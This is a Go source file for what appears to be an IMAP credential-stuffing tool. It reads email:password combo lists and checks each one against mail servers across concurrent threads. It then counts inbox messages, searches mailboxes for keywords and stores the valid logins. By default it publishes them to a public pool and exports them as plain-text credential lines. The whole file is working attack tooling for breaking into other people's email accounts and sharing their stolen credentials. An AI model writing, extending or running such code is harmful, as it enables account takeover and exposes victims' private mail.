// Package checkrun runs the concurrent IMAP credential checker and keeps
// live progress state for the admin panel.
package checkrun

import (
	"context"
	"strings"
	"sync"
	"time"

	"mapriv/internal/imapx"
	"mapriv/internal/store"
)

type Combo struct {
	Email    string
	Password string
}

// ParseCombos accepts "email:password" lines (blank/invalid lines ignored).
func ParseCombos(text string) []Combo {
	var out []Combo
	for _, line := range strings.Split(text, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		i := strings.Index(line, ":")
		if i <= 0 || i == len(line)-1 {
			continue
		}
		email := strings.ToLower(strings.TrimSpace(line[:i]))
		pw := strings.TrimSpace(line[i+1:])
		if email == "" || pw == "" || !strings.Contains(email, "@") {
			continue
		}
		out = append(out, Combo{Email: email, Password: pw})
	}
	return out
}

// ValidRow is a valid credential result surfaced to the UI.
type ValidRow struct {
	ID           int64  `json:"id"`
	Email        string `json:"email"`
	Password     string `json:"password"`
	Status       string `json:"status"`
	Server       string `json:"server"`
	MessageCount int    `json:"message_count"`
	KeywordFound bool   `json:"keyword_found"`
	TotalKeyword int    `json:"total_keyword"`
	Match        string `json:"match"`
	Error        string `json:"error"`
	IsPublic     bool   `json:"is_public"`
	Slug         string `json:"slug"`
	Saved        bool   `json:"saved"`
	Timestamp    string `json:"timestamp"`
}

// Manager owns the single active check job.
type Manager struct {
	st   *store.Store
	Pace time.Duration

	mu              sync.Mutex
	running         bool
	stopped         bool
	jobID           int64
	userID          int64
	total           int
	valid           int
	invalid         int
	vkw             int
	vnkw            int
	checked         int
	keywords        []string
	saveWithKeyword bool
	saveNoKeyword   bool
	rows            []ValidRow
	cancel          context.CancelFunc
	finished        chan struct{}
	wg              sync.WaitGroup
}

func New(st *store.Store) *Manager {
	m := &Manager{st: st, Pace: 500 * time.Millisecond}
	_ = st.MarkInterruptedJobs()
	// Restore the last job from SQLite so /get_status still shows the last
	// valid results after a restart (the DB is the source of truth).
	if job, err := st.LastJob(); err == nil && job != nil {
		m.jobID = job.ID
		m.userID = job.UserID
		m.total = job.Total
		m.valid = job.Valid
		m.invalid = job.Invalid
		m.vkw = job.ValidWithKeyword
		m.vnkw = job.ValidNoKeyword
		m.checked = job.Valid + job.Invalid
		if job.Keywords != "" {
			m.keywords = strings.Split(job.Keywords, ",")
		}
		if accs, err := st.AccountsByJob(job.ID); err == nil {
			for _, a := range accs {
				ts := ""
				if t, perr := time.Parse(time.RFC3339, a.LastCheckedAt); perr == nil {
					ts = t.Local().Format("15:04:05")
				}
				m.rows = append(m.rows, ValidRow{
					ID: a.ID, Email: a.Email, Password: a.Password, Status: "valid",
					Server: a.Server, MessageCount: a.MessageCount, KeywordFound: a.KeywordFound,
					TotalKeyword: a.TotalKeyword, Match: a.Match, Error: a.Error,
					IsPublic: a.IsPublic, Slug: a.PublicSlug, Saved: true, Timestamp: ts,
				})
			}
		}
	}
	return m
}

// Start launches a new check job. Any running job is stopped first.
// saveWithKeyword / saveNoKeyword control which valid results are persisted to
// the database (and therefore possibly auto-published); unchecked results still
// appear in the live Valid results table but are not stored. Empty-inbox
// results (message_count 0) are never stored or published.
func (m *Manager) Start(userID int64, combos []Combo, keywords []string, threads int, saveWithKeyword, saveNoKeyword bool) (int64, error) {
	m.stopAndWait()

	if threads < 1 {
		threads = 1
	}
	if threads > len(combos) {
		threads = len(combos)
	}
	kwLabel := strings.Join(keywords, ",")
	jobID, err := m.st.CreateJob(userID, len(combos), kwLabel)
	if err != nil {
		return 0, err
	}

	ctx, cancel := context.WithCancel(context.Background())

	m.mu.Lock()
	m.running = true
	m.stopped = false
	m.jobID = jobID
	m.userID = userID
	m.total = len(combos)
	m.valid, m.invalid, m.vkw, m.vnkw, m.checked = 0, 0, 0, 0, 0
	m.rows = []ValidRow{}
	m.keywords = keywords
	m.saveWithKeyword = saveWithKeyword
	m.saveNoKeyword = saveNoKeyword
	m.cancel = cancel
	m.finished = make(chan struct{})
	m.wg.Add(threads)
	m.mu.Unlock()

	ch := make(chan Combo)
	for i := 0; i < threads; i++ {
		go func() {
			defer m.wg.Done()
			for combo := range ch {
				if ctx.Err() != nil {
					continue // drain the channel so the feeder can exit
				}
				m.runOne(ctx, combo)
				if m.Pace > 0 {
					select {
					case <-time.After(m.Pace):
					case <-ctx.Done():
					}
				}
			}
		}()
	}
	go func() {
		defer close(ch)
		for _, c := range combos {
			if ctx.Err() != nil {
				return
			}
			ch <- c
		}
	}()
	go m.finish(ctx, jobID)
	return jobID, nil
}

func (m *Manager) runOne(ctx context.Context, combo Combo) {
	combo.Email = strings.ToLower(strings.TrimSpace(combo.Email))
	res := imapx.Check(m.st, combo.Email, combo.Password, m.keywords)
	nowS := time.Now().Format("15:04:05")

	m.mu.Lock()
	defer m.mu.Unlock()
	m.checked++
	if res.Status == "valid" {
		m.valid++
		if len(m.keywords) > 0 {
			if res.KeywordFound {
				m.vkw++
			} else {
				m.vnkw++
			}
		} else {
			m.vnkw++
		}
		shouldSave := m.saveNoKeyword
		if len(m.keywords) > 0 && res.KeywordFound {
			shouldSave = m.saveWithKeyword
		}
		shouldSave = shouldSave && res.MessageCount > 0
		row := ValidRow{
			Email: combo.Email, Password: combo.Password, Status: "valid",
			Server: res.Server, MessageCount: res.MessageCount, KeywordFound: res.KeywordFound,
			TotalKeyword: res.TotalKeyword, Match: res.Match, Error: res.Error,
			Saved: shouldSave, Timestamp: nowS,
		}
		if shouldSave {
			acc := &store.Account{
				Email: combo.Email, Password: combo.Password, Server: res.Server,
				Host: res.Host, Port: res.Port, Status: "valid", MessageCount: res.MessageCount,
				KeywordFound: res.KeywordFound, TotalKeyword: res.TotalKeyword, Match: res.Match,
				Error: res.Error, JobID: m.jobID, UserID: m.userID,
				// Saved valid results go straight to the public pool unless auto_publish is off.
				IsPublic: m.st.GetSettingBool("auto_publish", true),
			}
			if _, err := m.st.UpsertAccount(acc); err == nil {
				row.ID, row.Email = acc.ID, acc.Email
				row.IsPublic, row.Slug = acc.IsPublic, acc.PublicSlug
			} else {
				row.Saved = false
				row.Error = err.Error()
			}
		}
		// Re-checking the same mailbox updates its single row instead of
		// showing duplicates in the live valid table.
		merged := false
		for i := range m.rows {
			if strings.EqualFold(m.rows[i].Email, row.Email) {
				m.rows[i] = row
				merged = true
				break
			}
		}
		if !merged {
			m.rows = append(m.rows, row)
		}
	} else {
		m.invalid++
	}
}

func (m *Manager) finish(ctx context.Context, jobID int64) {
	m.wg.Wait()
	m.mu.Lock()
	status := "completed"
	if ctx.Err() != nil {
		status = "stopped"
	}
	m.running = false
	m.stopped = status == "stopped"
	valid, invalid, vkw, vnkw := m.valid, m.invalid, m.vkw, m.vnkw
	fin := m.finished
	m.mu.Unlock()
	_ = m.st.FinishJob(jobID, status, valid, invalid, vkw, vnkw)
	if fin != nil {
		close(fin)
	}
}

// stopAndWait cancels the active job and waits until its finalizer has run,
// so a new Start never races with the previous job's state reset.
func (m *Manager) stopAndWait() {
	m.mu.Lock()
	cancel, fin := m.cancel, m.finished
	m.mu.Unlock()
	if cancel != nil {
		cancel()
	}
	if fin == nil {
		return
	}
	select {
	case <-fin:
	case <-time.After(30 * time.Second):
	}
}

// Stop cancels the active job; the finalizer records it as stopped.
func (m *Manager) Stop() {
	m.mu.Lock()
	cancel, running := m.cancel, m.running
	m.mu.Unlock()
	if running && cancel != nil {
		cancel()
	}
}

// Running reports whether a job is active.
func (m *Manager) Running() bool {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.running
}

// Status mirrors the original /get_status payload.
func (m *Manager) Status() map[string]any {
	m.mu.Lock()
	defer m.mu.Unlock()
	rows := make([]ValidRow, len(m.rows))
	copy(rows, m.rows)
	return map[string]any{
		"running":            m.running,
		"job_id":             m.jobID,
		"total":              m.total,
		"valid_count":        m.valid,
		"invalid_count":      m.invalid,
		"valid_with_keyword": m.vkw,
		"valid_no_keyword":   m.vnkw,
		"total_checked":      m.checked,
		"valid_emails":       rows,
	}
}

// ValidText formats the valid results as plain text (copy/export).
func (m *Manager) ValidText() string {
	m.mu.Lock()
	defer m.mu.Unlock()
	var b strings.Builder
	for _, r := range m.rows {
		b.WriteString(r.Email + ":" + r.Password)
		b.WriteString(" | INBOX: " + itoa(r.MessageCount))
		if len(m.keywords) > 0 {
			b.WriteString(" | KEYWORD: " + itoa(r.TotalKeyword))
		}
		b.WriteString(" | " + r.Timestamp + "\n")
	}
	return b.String()
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var buf [20]byte
	i := len(buf)
	for n > 0 {
		i--
		buf[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		buf[i] = '-'
	}
	return string(buf[i:])
}
